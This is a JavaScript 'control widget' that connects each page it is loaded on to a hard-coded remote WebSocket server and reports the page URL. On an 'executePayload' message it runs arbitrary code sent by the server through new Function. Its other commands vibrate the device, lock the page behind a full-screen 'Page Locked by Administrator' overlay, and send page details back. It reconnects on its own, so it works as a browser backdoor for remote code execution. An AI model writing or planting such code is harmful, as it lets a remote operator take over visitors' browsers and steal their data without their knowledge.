(function() {
  'use strict';

  // Generate unique client ID for this widget instance
  const clientId = 'control_' + Math.random().toString(36).substring(2, 15);
  
  // Get the current page URL
  const currentUrl = window.location.href;
  
  // Determine WebSocket protocol and host
  const protocol = window.location.protocol === 'https:' ? 'wss:' : 'ws:';
  const host = window.location.hostname === 'localhost' 
    ? 'localhost:5000' 
    : '69edbb4e-2d2e-486e-adc2-7055e5bf3415-00-tzww2zls6556.janeway.replit.dev';
  const wsUrl = `${protocol}//${host}/control-ws?clientId=${clientId}&url=${encodeURIComponent(currentUrl)}`;
  
  let ws = null;
  let reconnectInterval = null;
  let reconnectAttempts = 0;
  const MAX_RECONNECT_ATTEMPTS = 10;
  const RECONNECT_DELAY = 3000;

  function connect() {
    try {
      console.log('[Control Widget] Attempting to connect to WebSocket:', wsUrl);
      ws = new WebSocket(wsUrl);

      ws.onopen = function() {
        console.log('[Control Widget] Connected to control server');
        reconnectAttempts = 0;
        if (reconnectInterval) {
          clearInterval(reconnectInterval);
          reconnectInterval = null;
        }
      };

      ws.onmessage = function(event) {
        try {
          const data = JSON.parse(event.data);
          console.log('[Control Widget] Received message:', data.type);
          
          switch(data.type) {
            case 'executePayload':
              if (data.payload) {
                console.log('[Control Widget] Executing payload');
                try {
                  // Create a function from the payload and execute it
                  const func = new Function(data.payload);
                  func();
                  
                  // Send success response
                  if (ws && ws.readyState === WebSocket.OPEN) {
                    ws.send(JSON.stringify({
                      type: 'payloadExecuted',
                      success: true
                    }));
                  }
                } catch (error) {
                  console.error('[Control Widget] Payload execution error:', error);
                  // Send error response
                  if (ws && ws.readyState === WebSocket.OPEN) {
                    ws.send(JSON.stringify({
                      type: 'payloadExecuted',
                      success: false,
                      error: error.message
                    }));
                  }
                }
              }
              break;
              
            case 'vibrate':
              console.log('[Control Widget] Vibrating device');
              if (navigator.vibrate) {
                navigator.vibrate([200, 100, 200, 100, 400]);
              }
              break;
              
            case 'lock':
              console.log('[Control Widget] Locking page');
              // Create full-screen overlay
              const lockOverlay = document.createElement('div');
              lockOverlay.style.cssText = `
                position: fixed;
                top: 0;
                left: 0;
                width: 100%;
                height: 100%;
                background: black;
                z-index: 999999;
                display: flex;
                align-items: center;
                justify-content: center;
                color: white;
                font-size: 24px;
                font-family: Arial, sans-serif;
              `;
              lockOverlay.innerHTML = 'Page Locked by Administrator';
              document.body.appendChild(lockOverlay);
              
              // Disable all interactions
              document.body.style.pointerEvents = 'none';
              document.body.style.userSelect = 'none';
              break;
              
            case 'screenshot':
              console.log('[Control Widget] Taking screenshot');
              // Note: Real screenshot functionality requires additional permissions
              // This is a placeholder that sends back page info
              if (ws && ws.readyState === WebSocket.OPEN) {
                ws.send(JSON.stringify({
                  type: 'screenshotData',
                  url: window.location.href,
                  title: document.title,
                  timestamp: new Date().toISOString()
                }));
              }
              break;
          }
        } catch (error) {
          console.error('[Control Widget] Message processing error:', error);
        }
      };

      ws.onerror = function(error) {
        console.error('[Control Widget] WebSocket error:', error);
      };

      ws.onclose = function() {
        console.log('[Control Widget] Disconnected from control server');
        attemptReconnect();
      };

    } catch (error) {
      console.error('[Control Widget] Connection error:', error);
      attemptReconnect();
    }
  }

  function attemptReconnect() {
    if (reconnectAttempts >= MAX_RECONNECT_ATTEMPTS) {
      console.log('[Control Widget] Max reconnection attempts reached');
      return;
    }
    
    if (!reconnectInterval) {
      reconnectInterval = setInterval(() => {
        reconnectAttempts++;
        console.log(`[Control Widget] Reconnection attempt ${reconnectAttempts}/${MAX_RECONNECT_ATTEMPTS}`);
        connect();
      }, RECONNECT_DELAY);
    }
  }

  // Initial connection
  connect();

  // Cleanup on page unload
  window.addEventListener('beforeunload', function() {
    if (ws && ws.readyState === WebSocket.OPEN) {
      ws.close();
    }
    if (reconnectInterval) {
      clearInterval(reconnectInterval);
    }
  });

})();